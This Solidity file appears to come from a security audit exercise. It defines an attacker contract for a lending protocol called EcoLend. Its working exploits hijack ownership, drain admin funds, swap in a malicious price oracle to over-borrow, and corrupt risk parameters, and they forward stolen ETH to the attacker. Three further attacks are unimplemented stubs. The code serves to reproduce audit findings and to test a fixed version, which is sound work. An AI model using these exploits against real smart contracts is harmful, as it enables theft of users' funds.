// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { IEcoLend } from "../interfaces/IEcoLend.sol";

/// @notice Minimal interface for MaliciousOracle used in F-02 price inflation attacks.
interface IMaliciousOracle {
    function setPrice(uint256 newPrice) external;
}

/// @title  EcoLendAttaquant — Shared Exploit Contract (Step 2 & Step 4)
/// @notice Implements one reproducible attack entry point per audit finding (F-01 through F-08).
///         Designed to target any IEcoLend instance (EcoLend_vulnerable.sol in Step 2 and
///         EcoLend_Securise.sol in Step 4 resistance testing).
/// @dev    Ownership split to avoid merge conflicts:
///         - Rami:  F-01, F-02, F-03, F-06, F-08
///         - Rayen: F-04, F-05, F-07
contract EcoLendAttaquant {
    IEcoLend public immutable TARGET;
    address public immutable ATTACKER;

    error NotImplemented();
    error OnlyAttacker();
    error EthForwardFailed();
    error DirectEthFailed();

    modifier onlyAttacker() {
        if (msg.sender != ATTACKER) revert OnlyAttacker();
        _;
    }

    constructor(address target_) {
        TARGET = IEcoLend(target_);
        ATTACKER = msg.sender;
    }

    // =========================================================================
    // RAMI'S ATTACKS — F-01, F-02, F-03, F-06, F-08
    // =========================================================================

    /// @notice [F-01] Hijacks protocol ownership via unprotected transfererPropriete().
    function attackF01_takeOwnership() external onlyAttacker {
        TARGET.transfererPropriete(ATTACKER);
    }

    /// @notice [F-01] Drains protocol ETH via unprotected retirerFondsAdmin() and forwards it to ATTACKER.
    function attackF01_drainAdminFunds(uint256 amount) external onlyAttacker {
        TARGET.retirerFondsAdmin(amount);
        _forwardAllEthToAttacker();
    }

    /// @notice [F-01] Replaces the price oracle via unprotected modifierOracle().
    function attackF01_hijackOracle(address maliciousOracle) external onlyAttacker {
        TARGET.modifierOracle(maliciousOracle);
    }

    /// @notice [F-02] Points EcoLend at a malicious oracle, inflates ETH price, deposits minimal
    ///         collateral, borrows up to protocol liquidity, and forwards stolen ETH to ATTACKER.
    function attackF02_inflateOracleAndDrain(address maliciousOracle, uint256 fakePrice, uint256 borrowAmount)
        external
        payable
        onlyAttacker
    {
        TARGET.modifierOracle(maliciousOracle);
        IMaliciousOracle(maliciousOracle).setPrice(fakePrice);
        TARGET.deposerGarantie{ value: msg.value }();
        TARGET.emprunter(borrowAmount);
        _forwardAllEthToAttacker();
    }

    /// @notice [F-03] Front-runs post-deployment oracle initialization when oraclePrix == address(0).
    function attackF03_frontRunOracleInit(address maliciousOracle) external onlyAttacker {
        TARGET.modifierOracle(maliciousOracle);
    }

    /// @notice [F-06] Sets out-of-bounds / inverted risk parameters to break solvency or DoS withdrawals.
    function attackF06_setInvalidParameters(uint256 newSeuil, uint256 newRatio, uint256 newTaux) external onlyAttacker {
        TARGET.modifierSeuilLiquidation(newSeuil);
        TARGET.modifierRatioEmprunt(newRatio);
        TARGET.modifierTauxInteret(newTaux);
    }

    /// @notice [F-08] Sends raw ETH directly to target's receive() to create unaccounted accounting drift.
    function attackF08_sendDirectEth() external payable onlyAttacker {
        (bool ok,) = payable(address(TARGET)).call{ value: msg.value }("");
        if (!ok) revert DirectEthFailed();
    }

    function _forwardAllEthToAttacker() internal {
        uint256 bal = address(this).balance;
        if (bal > 0) {
            (bool ok,) = payable(ATTACKER).call{ value: bal }("");
            if (!ok) revert EthForwardFailed();
        }
    }

    // =========================================================================
    // RAYEN'S ATTACKS — F-04, F-05, F-07
    // =========================================================================

    /// @notice [F-04] Exploits ETH/USD unit mismatch to borrow far above true collateral value.
    function attackF04_overborrowUnitMismatch(
        uint256 /* borrowAmount */
    )
        external
        payable
        onlyAttacker
    {
        // TODO [Rayen]: implement F-04 unit mismatch over-borrow
        revert NotImplemented();
    }

    /// @notice [F-05] Liquidates a victim position and seizes full collateral without repaying any debt.
    function attackF05_freeLiquidation(
        address /* victim */
    )
        external
        onlyAttacker
    {
        // TODO [Rayen]: implement F-05 free liquidation exploit
        revert NotImplemented();
    }

    /// @notice [F-07] Demonstrates interest accrual precision loss / ordering bug.
    function attackF07_interestAccrualDrift() external payable onlyAttacker {
        // TODO [Rayen]: implement F-07 interest precision exploit
        revert NotImplemented();
    }

    receive() external payable { }
}
